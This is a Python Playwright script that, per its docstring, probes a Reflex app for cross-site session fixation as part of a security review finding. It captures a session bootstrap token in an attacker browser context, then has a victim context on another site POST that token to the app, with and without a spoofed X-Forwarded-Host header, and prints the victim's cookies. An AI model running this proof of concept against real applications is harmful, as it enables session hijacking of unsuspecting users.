"""Cross-site session fixation probe (review finding on #8186).

usage: python g2_xsite.py <app url> <other-site page url> <host-resolver-rules>
1. An attacker context loads the app and keeps the WebSocket bootstrap credential its page would exchange (the exchange is aborted).
2. A victim context opens the page on the other site, which POSTs that credential to <app>/_reflex/session with credentials
   included, once with X-Forwarded-Host set to the other site's host and once without.
Prints the statuses the browser saw (preflight + POST), what the page could read, and the victim's cookies for the app.
"""

import json
import sys
from urllib.parse import urlparse

from playwright.sync_api import sync_playwright

APP, EVIL = sys.argv[1].rstrip("/"), sys.argv[2]
ARGS = ["--ignore-certificate-errors", "--no-proxy-server", "--host-resolver-rules=" + sys.argv[3]]
with sync_playwright() as p:
    b = p.chromium.launch(args=ARGS)
    actx = b.new_context(ignore_https_errors=True)
    got = []

    def grab(route, request):
        body = request.post_data or ""
        if request.method == "POST" and "session_token" in body:
            got.append(json.loads(body)["session_token"])
            route.abort()
        else:
            route.continue_()

    actx.route("**/_reflex/session", grab)
    ap = actx.new_page()
    ap.goto(APP + "/")
    for _ in range(60):
        if got:
            break
        ap.wait_for_timeout(250)
    actx.close()
    token = got[0] if got else "forged"
    print("attacker_credential:", "real" if got else "none captured, using a forged one")

    vctx = b.new_context(ignore_https_errors=True)
    vp = vctx.new_page()
    seen = []
    vp.on("response", lambda r: seen.append(f"{r.request.method} {urlparse(r.url).path} {r.status}") if "/_reflex/session" in r.url else None)
    vp.on("requestfailed", lambda r: seen.append(f"FAILED {r.request.method if hasattr(r, 'request') else r.method} {r.url} {r.failure}") if "/_reflex/session" in r.url else None)
    vp.goto(EVIL)
    other_host = urlparse(EVIL).hostname
    for label, xfh in (("with_xfh", other_host), ("without_xfh", None)):
        seen.clear()
        res = vp.evaluate("([t, x, k]) => go(t, x, k)", [APP, xfh, token])
        vp.wait_for_timeout(500)
        print(f"{label}: page_read={res!r} network={seen}")
    cookies = [c for c in vctx.cookies() if urlparse(APP).hostname in c["domain"]]
    print("victim_cookies_for_app:", [(c["name"], c.get("partitionKey")) for c in cookies])
    b.close()
